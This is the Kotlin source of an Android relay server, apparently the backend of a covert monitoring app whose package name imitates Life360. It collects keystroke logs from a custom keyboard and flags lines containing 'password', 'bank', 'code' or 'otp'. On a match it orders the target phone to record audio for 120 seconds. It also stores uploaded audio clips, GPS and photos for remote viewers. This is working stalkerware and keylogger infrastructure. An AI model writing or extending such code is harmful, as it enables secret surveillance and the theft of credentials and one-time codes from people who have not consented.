package com.you.life360monitor

import android.content.Context
import fi.iki.elonen.NanoHTTPD
import fi.iki.elonen.NanoWSD
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.IOException

class RelayServer(private val ctx: Context) : NanoWSD(8080) {

    private val prefs = ctx.getSharedPreferences("l360relay", 0)
    private val kv = AndroidRelayKV(prefs)
    private val clipsDir = File(ctx.filesDir, "clips").apply { mkdirs() }
    private val clipCatalog = ClipCatalog(clipsDir, kv)
    private val seenStore = SeenIdStore(kv)
    private val meta = RelayMetaStore(kv)
    private val lock = Any()
    private val viewers = mutableSetOf<Client>()
    private var device: Client? = null
    private val clips: ArrayDeque<JSONObject> get() = clipCatalog.clips
    private var settings: JSONObject? = null
    private val healthMap: JSONObject get() = meta.health
    private val alerts: ArrayDeque<JSONObject> get() = meta.alerts
    private val keysList: ArrayDeque<String> get() = meta.keys
    private val keyIdsList: ArrayDeque<String> get() = meta.keyIds
    private val keyAtsList: ArrayDeque<Long> get() = meta.keyAts
    private val keySessionsList: ArrayDeque<String> get() = meta.keySessions
    private val keySeq = java.util.concurrent.atomic.AtomicLong(0)
    private data class KeyFilter(val lines: List<String>, val ids: List<String>, val ats: List<Long>, val sessions: List<String>, val touched: Boolean)
    private val diagList = ArrayDeque<JSONObject>()
    private var photo: String?
        get() = meta.photo
        set(v) { meta.photo = v }
    private var gps: JSONObject?
        get() = meta.gps
        set(v) { meta.gps = v }
    private var down = maxOf(prefs.getLong("down", 0L), System.currentTimeMillis())
    private val pingThread = android.os.HandlerThread("relay-ping").also { it.start() }
    private val pingHandler = android.os.Handler(pingThread.looper)
    private val alive = java.util.concurrent.ConcurrentHashMap<Client, Boolean>()
    private val mqttClients = java.util.concurrent.CopyOnWriteArraySet<MqttClient>()
    private val mqttDownLock = Any()
    private val pendingMqttDown = ArrayDeque<String>()
    private val keySeen = HashSet<String>()
    private val keySeenOrder = ArrayDeque<String>()
    private val mqttUnauthed = java.util.concurrent.atomic.AtomicInteger(0)
    private val metaSaveHandler = android.os.Handler(android.os.Looper.getMainLooper())
    private var metaSavePending = false
    private val metaSaveTask = Runnable { metaSavePending = false; saveMeta() }
    private val pendingPush = ArrayDeque<String>()
    private val pendingBin = ArrayDeque<ByteArray>()
    private val pendingPushLock = Any()
    private var webViewEverAttached = false
    private val drainHandler = android.os.Handler(android.os.Looper.getMainLooper())
    private val drainRunnable = object : Runnable {
        override fun run() {
            drainPending()
            scheduleDrainCheck()
        }
    }
    private var kbSeenAt = 0L
    private var kbFull: Boolean? = null
    private var kbInserts = 0
    private var kbLastStatus = 0
    private var kbHost = ""
    private var clipBursts = 0
    private var clipLastBytes = 0
    private var clipLastDurMs = 0
    private var clipDropped = 0
    private var clipLastAt = 0L
    var downFallback: ((String) -> Boolean)? = null
    var onSettingsChanged: (() -> Unit)? = null

    private fun loadSettings(): JSONObject? = try {
        prefs.getString("settings", null)?.takeIf { it.isNotEmpty() }?.let { JSONObject(it) }
    } catch (e: Exception) { null }

    private fun saveSettings() {
        val s = synchronized(lock) { settings?.toString() ?: "{}" }
        prefs.edit().putString("settings", s).commit()
        try { onSettingsChanged?.invoke() } catch (e: Exception) {}
    }

    private fun saveClips() {
        synchronized(lock) { clipCatalog.save() }
    }

    private fun loadSeenIds() { seenStore.restore() }

    private fun loadKeySeen() {
        synchronized(lock) {
            keySeen.clear(); keySeenOrder.clear()
            val raw = prefs.getString("keySeen", "") ?: ""
            if (raw.isNotEmpty()) for (id in raw.split('\n')) {
                if (id.isNotEmpty() && keySeen.add(id)) keySeenOrder.addLast(id)
            }
            while (keySeenOrder.size > 20000) keySeen.remove(keySeenOrder.removeFirst())
        }
    }

    private fun saveKeySeen() {
        synchronized(lock) { prefs.edit().putString("keySeen", keySeenOrder.joinToString("\n")).commit() }
    }

    private fun firstSeenKey(id: String): Boolean = synchronized(lock) {
        if (id.isEmpty()) return true
        if (!keySeen.add(id)) return false
        keySeenOrder.addLast(id)
        while (keySeenOrder.size > 20000) keySeen.remove(keySeenOrder.removeFirst())
        prefs.edit().putString("keySeen", keySeenOrder.joinToString("\n")).commit()
        true
    }

    fun saveSeenIds() { seenStore.save() }

    fun firstSeen(id: String): Boolean = seenStore.firstSeen(id)

    private fun saveMeta() { synchronized(lock) { meta.save() } }

    private fun scheduleMetaSave() {
        synchronized(lock) {
            if (metaSavePending) return
            metaSavePending = true
        }
        metaSaveHandler.postDelayed(metaSaveTask, 150)
    }

    private fun flushMetaSave() {
        metaSaveHandler.removeCallbacks(metaSaveTask)
        synchronized(lock) { metaSavePending = false }
        saveMeta()
    }

    private val pingRun = object : Runnable {
        override fun run() {
            val all = synchronized(lock) { viewers.toList() + (device?.let { listOf(it) } ?: emptyList()) }
            for (c in all) {
                if (!c.isOpen) { alive.remove(c); continue }
                if (alive[c] == false) { alive.remove(c); c.close(WebSocketFrame.CloseCode.GoingAway, "ping timeout", false); continue }
                alive[c] = false
                try { c.sendFrame(WebSocketFrame(WebSocketFrame.OpCode.Ping, true, ByteArray(0))) } catch (e: Exception) { alive.remove(c) }
            }
            pingHandler.postDelayed(this, 20_000)
        }
    }

    init {
        settings = loadSettings()
        clipCatalog.restore()
        loadSeenIds()
        meta.restore()
        loadKeySeen()
        synchronized(lock) {
            for (id in keyIdsList) if (id.isNotEmpty() && keySeen.add(id)) keySeenOrder.addLast(id)
            while (keySeenOrder.size > 20000) keySeen.remove(keySeenOrder.removeFirst())
        }
        saveKeySeen()
        sweep()
        pingHandler.postDelayed(pingRun, 20_000)
    }

    fun shutdown() {
        pingHandler.removeCallbacks(pingRun)
        pingThread.quitSafely()
        CounterCommit.flush()
        flushMetaSave()
        saveClips()
        saveSeenIds()
        saveKeySeen()
        saveSettings()
        synchronized(pendingPushLock) { pendingPush.clear(); pendingBin.clear() }
        try { stop() } catch (e: Exception) {}
    }

    private fun nextDown(): Long = synchronized(lock) {
        down += 1
        CounterCommit.stage(prefs) { it.putLong("down", down) }
        down
    }

    private fun bearer(s: NanoHTTPD.IHTTPSession): String? =
        s.headers["authorization"]?.replace(Regex("^Bearer +", RegexOption.IGNORE_CASE), "")

    private fun httpToken(s: NanoHTTPD.IHTTPSession): String? =
        bearer(s) ?: s.parameters["t"]?.firstOrNull() ?: s.parameters["token"]?.firstOrNull()

    private fun tailnetOrLoopback(addr: String?): Boolean {
        val raw = addr?.trim()?.removePrefix("::ffff:") ?: return false
        if (raw == "::1" || raw == "127.0.0.1" || raw.startsWith("127.")) return true
        if (raw.contains(':')) return raw.startsWith("fe80:") || raw.startsWith("fc") || raw.startsWith("fd")
        val p = raw.split('.').mapNotNull { it.toIntOrNull() }
        if (p.size != 4 || p.any { it !in 0..255 }) return false
        return p[0] == 100 && p[1] in 64..127
    }

    private fun localOrTailnet(addr: String?): Boolean {
        val raw = addr?.trim()?.removePrefix("::ffff:") ?: return false
        if (raw == "::1" || raw == "127.0.0.1" || raw.startsWith("127.")) return true
        if (raw.contains(':')) return raw.startsWith("fe80:") || raw.startsWith("fc") || raw.startsWith("fd")
        val p = raw.split('.').mapNotNull { it.toIntOrNull() }
        if (p.size != 4 || p.any { it !in 0..255 }) return false
        return p[0] == 10 || (p[0] == 172 && p[1] in 16..31) ||
            (p[0] == 192 && p[1] == 168) || (p[0] == 100 && p[1] in 64..127) ||
            (p[0] == 169 && p[1] == 254)
    }

    override fun serveHttp(session: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        if (!localOrTailnet(session.remoteIpAddress)) return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val uri = session.uri
        val tok = httpToken(session)
        return try {
            when {
                uri == "/geo" -> geo(session)
                uri == "/keys" -> keys(session)
                uri == "/diag" -> diag(session)
                uri == "/health" -> if (constEq(tok, BuildConfig.TOKEN) || constEq(tok, BuildConfig.VIEWER) || constEq(tok, BuildConfig.CONTROL)) ok(health()) else status(NanoHTTPD.Response.Status.FORBIDDEN)
                uri == "/upload" -> upload(session)
                uri.startsWith("/clips/") -> clip(uri.removePrefix("/clips/"), tok)
                uri == "/files" -> files(tok)
                uri == "/export" -> exportKeys(tok)
                uri == "/pair" -> if (constEq(tok, BuildConfig.TOKEN) || constEq(tok, BuildConfig.VIEWER) || constEq(tok, BuildConfig.CONTROL) || constEq(tok, Pairing.enrollmentToken(ctx))) ok(Pairing.payload(ctx).toString()) else status(NanoHTTPD.Response.Status.FORBIDDEN)
                uri == "/pair/qr.png" -> {
                    if (!constEq(tok, BuildConfig.TOKEN) && !constEq(tok, BuildConfig.VIEWER) && !constEq(tok, BuildConfig.CONTROL) && !constEq(tok, Pairing.enrollmentToken(ctx))) return status(NanoHTTPD.Response.Status.FORBIDDEN)
                    val png = Pairing.qrPng(Pairing.payload(ctx).toString())
                    NanoHTTPD.newFixedLengthResponse(
                        NanoHTTPD.Response.Status.OK, "image/png",
                        java.io.ByteArrayInputStream(png), png.size.toLong())
                }
                else -> asset(uri)
            }
        } catch (e: Exception) {
            NanoHTTPD.newFixedLengthResponse(NanoHTTPD.Response.Status.INTERNAL_ERROR, "text/plain", "err")
        }
    }

    private val upSeen = java.util.concurrent.atomic.AtomicLong(0)
    private val geoCache = HashMap<String, String>()

    private fun newKeyId(): String =
        "srv-" + java.lang.Long.toString(System.currentTimeMillis(), 36) + "-" + java.lang.Long.toString(keySeq.incrementAndGet(), 36)

    private fun keyTimeMs(v: Long?, fallback: Long): Long {
        val n = v ?: return fallback
        if (n <= 0) return fallback
        return if (n < 100000000000L) n * 1000 else n
    }

    private fun keyLines(raw: List<String>, idArr: JSONArray?, atArr: JSONArray?, sessArr: JSONArray?): KeyFilter {
        val out = ArrayList<String>()
        val outIds = ArrayList<String>()
        val outAts = ArrayList<Long>()
        val outSessions = ArrayList<String>()
        var touched = false
        val fallback = System.currentTimeMillis()
        val idsGiven = idArr != null && idArr.length() > 0
        val idsComplete = idsGiven && idArr!!.length() >= raw.size
        for (i in raw.indices) {
            val lid = if (idsComplete) idArr?.optString(i)?.trim()?.take(100).orEmpty() else ""
            val id: String
            if (lid.isNotEmpty()) {
                touched = true
                if (!firstSeenKey(lid)) continue
                id = lid
            } else {
                val atRaw = if (atArr != null && !atArr.isNull(i)) atArr.optString(i, "") else ""
                val md = java.security.MessageDigest.getInstance("SHA-1")
                val digest = md.digest((i.toString() + "|" + atRaw + "|" + raw[i]).toByteArray(Charsets.UTF_8))
                id = "h-" + digest.joinToString("") { "%02x".format(it) }.take(16)
                if (!firstSeenKey(id)) continue
            }
            out.add(raw[i])
            outIds.add(id)
            outAts.add(keyTimeMs(if (atArr != null && !atArr.isNull(i)) atArr.optLong(i, 0L) else null, fallback))
            outSessions.add(sessArr?.optString(i)?.take(32).orEmpty())
            if (idsGiven && !idsComplete) touched = true
        }
        return KeyFilter(out, outIds, outAts, outSessions, touched)
    }

    private fun keys(s: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        if (!constEq(httpToken(s), BuildConfig.TOKEN)) return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val declared = s.headers["content-length"]?.toIntOrNull() ?: -1
        val postData = if (declared in 0..262144) {
            try {
                val buf = ByteArray(declared)
                var off = 0
                while (off < declared) {
                    val r = s.inputStream.read(buf, off, declared - off)
                    if (r < 0) break
                    off += r
                }
                String(buf, 0, off, Charsets.UTF_8)
            } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
        } else {
            val body = HashMap<String, String>()
            try { s.parseBody(body) } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
            body["postData"] ?: ""
        }
        val o = try { JSONObject(postData) } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
        val arr = o.optJSONArray("lines") ?: return status(NanoHTTPD.Response.Status.NO_CONTENT)
        val raw = (0 until minOf(arr.length(), 50)).map { arr.optString(it) }
        if (raw.none { it.isNotEmpty() }) return status(NanoHTTPD.Response.Status.NO_CONTENT)
        val ids = o.optJSONArray("lineIds") ?: o.optJSONArray("ids")
        val filtered = keyLines(raw, ids, o.optJSONArray("ats") ?: o.optJSONArray("times"), o.optJSONArray("sessions"))
        val lines = filtered.lines
        if (filtered.touched) saveSeenIds()
        if (lines.isEmpty()) return status(NanoHTTPD.Response.Status.OK)
        healthMap.put("keylog", "")
        val m = JSONObject().put("type", "keys").put("lines", org.json.JSONArray(lines))
            .put("lineIds", org.json.JSONArray(filtered.ids))
            .put("ats", org.json.JSONArray(filtered.ats))
            .put("sessions", org.json.JSONArray(filtered.sessions))
            .put("at", System.currentTimeMillis())
        synchronized(lock) {
            for (i in lines.indices) {
                keysList.addFirst(lines[i]); keyIdsList.addFirst(filtered.ids[i])
                keyAtsList.addFirst(filtered.ats[i]); keySessionsList.addFirst(filtered.sessions[i])
            }
            while (keysList.size > 2000) keysList.removeLast()
            while (keyIdsList.size > 2000) keyIdsList.removeLast()
            while (keyAtsList.size > 2000) keyAtsList.removeLast()
            while (keySessionsList.size > 2000) keySessionsList.removeLast()
            meta.save()
        }
        broadcast(m.toString())
        pushText(m.toString())
        val kws = synchronized(lock) { settings?.optJSONArray("keywords")?.takeIf { it.length() > 0 } } ?: org.json.JSONArray(listOf("password", "bank", "code", "otp"))
        for (l in lines) for (i in 0 until kws.length()) {
            val k = kws.optString(i)
            if (k.isNotEmpty() && l.contains(k, ignoreCase = true)) {
                val a = JSONObject().put("type", "alert").put("title", "Keyword: " + k).put("reason", l)
                    .put("feature", "keywordTriggers").put("ok", true).put("at", System.currentTimeMillis() / 1000)
                synchronized(lock) { alerts.addFirst(a); while (alerts.size > 200) alerts.removeLast(); meta.save() }
                broadcast(a.toString())
                pushText(a.toString())
                sendToDevice(JSONObject().put("type", "cmd").put("cmd", "listen").put("seconds", 120).toString())
            }
        }
        return status(NanoHTTPD.Response.Status.OK)
    }

    private fun diag(s: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        val tok = httpToken(s)?.takeIf { it.isNotEmpty() }
        if (s.method == NanoHTTPD.Method.POST) {
            if (!constEq(tok, BuildConfig.TOKEN)) return status(NanoHTTPD.Response.Status.FORBIDDEN)
            val body = HashMap<String, String>()
            try { s.parseBody(body) } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
            val o = try { JSONObject(body["postData"] ?: "") } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
            val line = o.optString("line").take(400)
            if (line.isEmpty()) return status(NanoHTTPD.Response.Status.NO_CONTENT)
            val now = System.currentTimeMillis() / 1000
            val eventAt = Regex("^(\\d{10})\\s").find(line)?.groupValues?.get(1)?.toLongOrNull() ?: now
            Regex("\\bhost=([^\\s]+)").find(line)?.groupValues?.get(1)?.let { kbHost = it }
            if (Regex("\\bkb up\\b").containsMatchIn(line)) {
                kbSeenAt = eventAt
                val fm = Regex("\\bfull=(true|false|1|0)\\b", RegexOption.IGNORE_CASE).find(line)
                if (fm != null) kbFull = fm.groupValues[1].lowercase() in listOf("true", "1")
            }
            if (Regex("\\bkb nofull\\b").containsMatchIn(line)) kbFull = false
            Regex("\\bkb insert\\b[^\\n]*?\\bn=(\\d+)\\b").find(line)?.let {
                kbInserts = maxOf(kbInserts, it.groupValues[1].toIntOrNull() ?: 0)
            }
            Regex("\\bkb flush\\s+(\\d+)\\b").find(line)?.let {
                kbLastStatus = it.groupValues[1].toIntOrNull() ?: 0
            }
            if (Regex("\\bloc burst start\\b").containsMatchIn(line)) clipBursts++
            if (Regex("\\bloc burst drop\\b").containsMatchIn(line)) clipDropped++
            if (Regex("\\bloc burst done\\b").containsMatchIn(line)) {
                Regex("\\bdur=(\\d+)").find(line)?.groupValues?.get(1)?.toIntOrNull()?.let { clipLastDurMs = it }
                Regex("\\bbytes=(\\d+)").find(line)?.groupValues?.get(1)?.toIntOrNull()?.let { clipLastBytes = it }
                clipLastAt = now
            }
            synchronized(lock) {
                diagList.addFirst(JSONObject().put("at", System.currentTimeMillis() / 1000).put("line", line))
                while (diagList.size > 200) diagList.removeLast()
            }
            return status(NanoHTTPD.Response.Status.OK)
        }
        if (!constEq(tok, BuildConfig.TOKEN) && !constEq(tok, BuildConfig.VIEWER) && !constEq(tok, BuildConfig.CONTROL))
            return status(NanoHTTPD.Response.Status.FORBIDDEN)
        return ok(JSONObject().put("lines", JSONArray().also { a -> synchronized(lock) { diagList.forEach { a.put(it) } } }).toString())
    }

    private fun geo(s: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        val tok = httpToken(s)
        if (!constEq(tok, BuildConfig.TOKEN) && !constEq(tok, BuildConfig.VIEWER) && !constEq(tok, BuildConfig.CONTROL))
            return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val lat = s.parameters["lat"]?.firstOrNull() ?: return status(NanoHTTPD.Response.Status.BAD_REQUEST)
        val lon = s.parameters["lon"]?.firstOrNull() ?: return status(NanoHTTPD.Response.Status.BAD_REQUEST)
        val key = "$lat,$lon"
        synchronized(lock) { geoCache[key] }?.let { return ok(JSONObject().put("display_name", it).toString()) }
        return try {
            val c = java.net.URL("https://nominatim.openstreetmap.org/reverse?format=jsonv2&zoom=18&addressdetails=1&lat=$lat&lon=$lon").openConnection() as java.net.HttpURLConnection
            c.setRequestProperty("User-Agent", "life360-monitor")
            c.connectTimeout = 4000; c.readTimeout = 4000
            val name = JSONObject(c.inputStream.bufferedReader().readText()).optString("display_name")
            if (name.isNotEmpty()) synchronized(lock) {
                if (geoCache.size > 500) geoCache.clear()
                geoCache[key] = name
            }
            ok(JSONObject().put("display_name", name).toString())
        } catch (e: Exception) { status(NanoHTTPD.Response.Status.INTERNAL_ERROR) }
    }

    private fun keylogHealth(): JSONObject {
        val now = System.currentTimeMillis() / 1000
        val age = if (kbSeenAt > 0) maxOf(0L, now - kbSeenAt) else -1L
        val state = when {
            kbSeenAt == 0L -> "never seen"
            age > 86400 -> "keyboard not selected"
            kbFull == false -> "full access off"
            kbInserts == 0 -> "no inserts"
            kbLastStatus == 403 -> "token rejected"
            kbLastStatus != 200 -> "flush $kbLastStatus"
            else -> "ok"
        }
        return JSONObject()
            .put("state", state)
            .put("seenAge", if (kbSeenAt > 0) age else JSONObject.NULL)
            .put("full", kbFull ?: JSONObject.NULL)
            .put("inserts", kbInserts)
            .put("lastStatus", kbLastStatus)
            .put("host", kbHost)
    }

    private fun clipsHealth(): JSONObject = JSONObject()
        .put("bursts", clipBursts)
        .put("lastBytes", clipLastBytes)
        .put("lastDurMs", clipLastDurMs)
        .put("dropped", clipDropped)
        .put("lastAt", clipLastAt)

    private fun health(): String {
        val d = synchronized(lock) { device }
        val dOpen = d != null && d.isOpen
        return JSONObject()
            .put("ok", true)
            .put("serviceReady", RelayService.ready())
            .put("webViewAttached", RelayService.webView != null)
            .put("device", dOpen)
            .put("deviceReady", dOpen)
            .put("viewers", synchronized(lock) { viewers.size })
            .put("health", healthMap)
            .put("keylog", keylogHealth())
            .put("clips", clipsHealth())
            .put("clipsBytes", clipsDir.listFiles()?.sumOf { it.length() } ?: 0L)
            .put("down", down.toString())
            .put("up", maxOf(RelayCrypto.seen(), Crypto.seen()).toString())
            .put("settings", synchronized(lock) { settings } ?: JSONObject())
            .put("alerts", synchronized(lock) { alerts.size })
            .put("broker", if (externalBrokerEnabled()) "external" else "embedded")
            .put("mqttClients", mqttClients.size)
            .put("mqttUnauthed", mqttUnauthed.get())
            .put("foregroundServiceType", RelayService.foregroundServiceType)
            .put("tls", "off")
            .put("certAge", -1)
            .toString()
    }

    private fun fail(s: NanoHTTPD.Response.Status, msg: String): NanoHTTPD.Response {
        val r = NanoHTTPD.newFixedLengthResponse(s, "application/json", "{\"error\":\"$msg\"}")
        r.addHeader("Access-Control-Allow-Origin", "*")
        return r
    }

    private fun upload(session: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        if (!constEq(httpToken(session), BuildConfig.TOKEN)) return fail(NanoHTTPD.Response.Status.FORBIDDEN, "bad token")
        val name = validClipName(session.parameters["name"]?.firstOrNull() ?: "clip.wav") ?: return fail(NanoHTTPD.Response.Status.BAD_REQUEST, "bad name")
        val max = 8 * 1024 * 1024
        val declared = session.headers["content-length"]?.toIntOrNull() ?: -1
        if (declared > max) return fail(NanoHTTPD.Response.Status.PAYLOAD_TOO_LARGE, "too large")
        val out = java.io.ByteArrayOutputStream()
        val buf = ByteArray(64 * 1024)
        if (declared >= 0) {
            var off = 0
            while (off < declared) {
                val r = session.inputStream.read(buf, 0, minOf(buf.size, declared - off))
                if (r < 0) break
                out.write(buf, 0, r); off += r
            }
        } else {
            while (true) {
                val r = session.inputStream.read(buf)
                if (r < 0) break
                out.write(buf, 0, r)
                if (out.size() > max) return fail(NanoHTTPD.Response.Status.PAYLOAD_TOO_LARGE, "too large")
            }
        }
        val body = out.toByteArray()
        if (body.size < 29) return fail(NanoHTTPD.Response.Status.BAD_REQUEST, "body too short")
        val plain = RelayCrypto.openClip(name, body) ?: return fail(NanoHTTPD.Response.Status.BAD_REQUEST, "decrypt failed")
        if (!SavePolicy.isWav(plain)) return fail(NanoHTTPD.Response.Status.BAD_REQUEST, "invalid wav")
        val safeName = SavePolicy.safeName(name, "clip.wav").let { if (it.endsWith(".wav")) it else "$it.wav" }
        File(clipsDir, safeName).writeBytes(plain)
        val downloadSaved = Saver.save(ctx, safeName, plain, "audio/wav", "clips") != null
        val item = JSONObject()
            .put("type", "clip")
            .put("name", safeName)
            .put("dev", (session.parameters["dev"]?.firstOrNull() ?: "").take(64))
            .put("seconds", (session.parameters["seconds"]?.firstOrNull()?.toDoubleOrNull() ?: 0.0).coerceIn(0.0, 3600.0))
            .put("session", (session.parameters["session"]?.firstOrNull() ?: "-").take(64))
            .put("downloadSaved", downloadSaved)
            .put("bytes", plain.size)
            .put("at", System.currentTimeMillis())
            .put("url", "/clips/" + safeName + "?t=" + BuildConfig.VIEWER)
        synchronized(lock) {
            clipCatalog.upsert(item)
            clipCatalog.save()
        }
        sweep()
        broadcast(item.toString())
        return status(NanoHTTPD.Response.Status.OK)
    }

    private fun exportKeys(tok: String?): NanoHTTPD.Response {
        if (!constEq(tok, BuildConfig.TOKEN) && !constEq(tok, BuildConfig.VIEWER) && !constEq(tok, BuildConfig.CONTROL)) return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val arr = JSONArray()
        synchronized(lock) { keysList.forEach { arr.put(it) } }
        return ok(arr.toString())
    }

    private fun files(tok: String?): NanoHTTPD.Response {
        if (!constEq(tok, BuildConfig.TOKEN) && !constEq(tok, BuildConfig.VIEWER) && !constEq(tok, BuildConfig.CONTROL)) return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val arr = JSONArray()
        clipsDir.listFiles()?.filter { it.isFile && it.name.endsWith(".wav") }
            ?.sortedByDescending { it.lastModified() }?.take(500)?.forEach {
                arr.put(JSONObject().put("name", it.name).put("bytes", it.length()).put("at", it.lastModified()))
            }
        return ok(JSONObject().put("files", arr).toString())
    }

    private fun clip(name: String, tok: String?): NanoHTTPD.Response {
        if (!constEq(tok, BuildConfig.VIEWER) && !constEq(tok, BuildConfig.CONTROL) && !constEq(tok, BuildConfig.TOKEN))
            return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val bare = validClipName(name) ?: return status(NanoHTTPD.Response.Status.NOT_FOUND)
        val f = File(clipsDir, bare)
        if (!f.isFile) return status(NanoHTTPD.Response.Status.NOT_FOUND)
        val bytes = try { f.readBytes() } catch (e: Exception) { return status(NanoHTTPD.Response.Status.NOT_FOUND) }
        if (!SavePolicy.isWav(bytes)) return status(NanoHTTPD.Response.Status.NOT_FOUND)
        val r = NanoHTTPD.newFixedLengthResponse(
            NanoHTTPD.Response.Status.OK, "audio/wav", bytes.inputStream(), bytes.size.toLong())
        r.addHeader("Access-Control-Allow-Origin", "*")
        return r
    }

    private fun validClipName(raw: String): String? {
        val name = raw.trim()
        if (name.isEmpty() || name.length > 128 || name == "." || name == "..") return null
        if (name.contains('/') || name.contains('\\')) return null
        if (name.any { it.code < 32 }) return null
        return name
    }

    private fun asset(uri: String): NanoHTTPD.Response {
        val segs = java.util.ArrayDeque<String>()
        for (seg in uri.substringBefore('?').substringBefore('#').split('/')) {
            when (seg) {
                "", "." -> {}
                ".." -> segs.pollLast()
                else -> segs.addLast(seg)
            }
        }
        val path = "public/" + segs.joinToString("/").ifEmpty { "index.html" }
        val body = try { ctx.assets.open(path).use { it.readBytes() } } catch (e: Exception) {
            return NanoHTTPD.newFixedLengthResponse(
                NanoHTTPD.Response.Status.NOT_FOUND, "text/plain", "not found")
        }
        val mime = when (path.substringAfterLast('.', "")) {
            "html" -> "text/html"
            "js" -> "application/javascript"
            "css" -> "text/css"
            "json" -> "application/json"
            else -> "application/octet-stream"
        }
        return NanoHTTPD.newFixedLengthResponse(
            NanoHTTPD.Response.Status.OK, mime, body.inputStream(), body.size.toLong())
    }

    private fun ok(b: String): NanoHTTPD.Response {
        val r = NanoHTTPD.newFixedLengthResponse(NanoHTTPD.Response.Status.OK, "application/json", b)
        r.addHeader("Access-Control-Allow-Origin", "*")
        return r
    }

    private fun status(s: NanoHTTPD.Response.Status): NanoHTTPD.Response {
        val r = NanoHTTPD.newFixedLengthResponse(s, "text/plain", "")
        r.addHeader("Access-Control-Allow-Origin", "*")
        return r
    }

    fun sweep() {
        val now = System.currentTimeMillis()
        val currentSettings = settings
        val files = clipsDir.listFiles()?.filter { it.isFile }?.map {
            ClipSweepFile(it.name, it.length(), it.lastModified())
        } ?: emptyList()
        val doomed = ClipSweepRules.plan(files, currentSettings, now).toHashSet()
        val removed = HashSet<String>()
        clipsDir.listFiles()?.forEach { if (it.isFile && doomed.contains(it.name) && it.delete()) removed.add(it.name) }
        val cut = ClipSweepRules.cutoff(currentSettings, now)
        synchronized(lock) {
            clipCatalog.remove { removed.contains(it.optString("name")) || it.optLong("at") < cut }
            clipCatalog.save()
        }
    }

    private fun snapshot(): String {
        val a = JSONArray()
        synchronized(lock) {
            clips.forEach { c ->
                val o = JSONObject(c.toString())
                o.put("url", "/clips/" + c.optString("name") + "?t=" + BuildConfig.VIEWER)
                a.put(o)
            }
        }
        val s = JSONObject()
            .put("type", "snapshot")
            .put("online", synchronized(lock) { device != null })
            .put("clips", a)
            .put("alerts", JSONArray().also { a -> synchronized(lock) { alerts.forEach { a.put(it) } } })
            .put("settings", settings ?: JSONObject())
            .put("keys", org.json.JSONArray().also { a -> synchronized(lock) { keysList.take(200).forEach { a.put(it) } } })
            .put("keyIds", org.json.JSONArray().also { a -> synchronized(lock) { keyIdsList.take(200).forEach { a.put(it) } } })
            .put("keyAts", org.json.JSONArray().also { a -> synchronized(lock) { keyAtsList.take(200).forEach { a.put(it) } } })
            .put("keySessions", org.json.JSONArray().also { a -> synchronized(lock) { keySessionsList.take(200).forEach { a.put(it) } } })
            .put("hist", JSONArray().also { a -> synchronized(lock) { meta.hist.forEach { a.put(it) } } })
            .put("health", healthMap)
        photo?.let { s.put("photo", it) }
        gps?.let { s.put("gps", it) }
        return s.toString()
    }

    fun sendToDevice(plain: String): Boolean {
        val d = synchronized(lock) { device }
        if (d != null && d.isOpen) {
            val sealed = RelayCrypto.seal(plain, 1, nextDown())
            if (sealed != null && d.sendText(sealed)) return true
        }
        return downFallback?.invoke(plain) ?: false
    }

    fun handleControl(plain: String): Boolean {
        val m = try { JSONObject(plain) } catch (e: Exception) { null }
        if (m != null && m.optString("type") == "settings") {
            synchronized(lock) {
                val s = settings ?: JSONObject().also { settings = it }
                m.optJSONObject("values")?.let { v ->
                    val vk = v.keys()
                    while (vk.hasNext()) { val k = vk.next(); s.put(k, v.get(k)) }
                }
                val mk = m.keys()
                while (mk.hasNext()) {
                    val k = mk.next()
                    if (k != "type" && k != "values" && k != "proto" && k != "dev" && k != "id") s.put(k, m.get(k))
                }
            }
            saveSettings()
            broadcast(plain)
        }
        return sendToDevice(plain)
    }

    fun externalBrokerEnabled(): Boolean = try { settings?.optBoolean("externalBroker", false) ?: false } catch (e: Exception) { false }

    private fun mqttTopic(name: String): String = Crypto.topic() + "/" + name

    private fun mqttRemLen(n: Int): ByteArray {
        val out = java.io.ByteArrayOutputStream()
        var x = n
        do {
            var b = x and 0x7f
            x = x ushr 7
            if (x > 0) b = b or 0x80
            out.write(b)
        } while (x > 0)
        return out.toByteArray()
    }

    private fun mqttFrame(type: Int, flags: Int, body: ByteArray): ByteArray {
        val out = java.io.ByteArrayOutputStream()
        out.write((type shl 4) or flags)
        out.write(mqttRemLen(body.size))
        out.write(body)
        return out.toByteArray()
    }

    private fun mqttStr(s: String): ByteArray {
        val b = s.toByteArray(Charsets.UTF_8)
        val out = java.io.ByteArrayOutputStream()
        out.write((b.size ushr 8) and 0xff)
        out.write(b.size and 0xff)
        out.write(b)
        return out.toByteArray()
    }

    fun publishEmbeddedDown(plain: String): Boolean {
        if (mqttClients.isEmpty()) return false
        val sealed = Crypto.seal(plain, 3) ?: return false
        val topic = mqttTopic("down")
        val pkt = mqttFrame(3, 0, mqttStr(topic) + sealed.toByteArray(Charsets.UTF_8))
        var sent = false
        mqttClients.forEach { c ->
            if (c.subscribed(topic)) { c.sendMqttBytes(pkt); sent = true }
        }
        if (!sent) {
            synchronized(mqttDownLock) {
                pendingMqttDown.addLast(plain)
                while (pendingMqttDown.size > 100) pendingMqttDown.removeFirst()
            }
            return true
        }
        return sent
    }

    private fun drainPendingMqttDown(client: MqttClient) {
        val pending = synchronized(mqttDownLock) {
            val copy = pendingMqttDown.toList()
            pendingMqttDown.clear()
            copy
        }
        if (pending.isEmpty()) return
        val topic = mqttTopic("down")
        for (plain in pending) {
            val sealed = Crypto.seal(plain, 3) ?: continue
            val pkt = mqttFrame(3, 0, mqttStr(topic) + sealed.toByteArray(Charsets.UTF_8))
            client.sendMqttBytes(pkt)
        }
    }

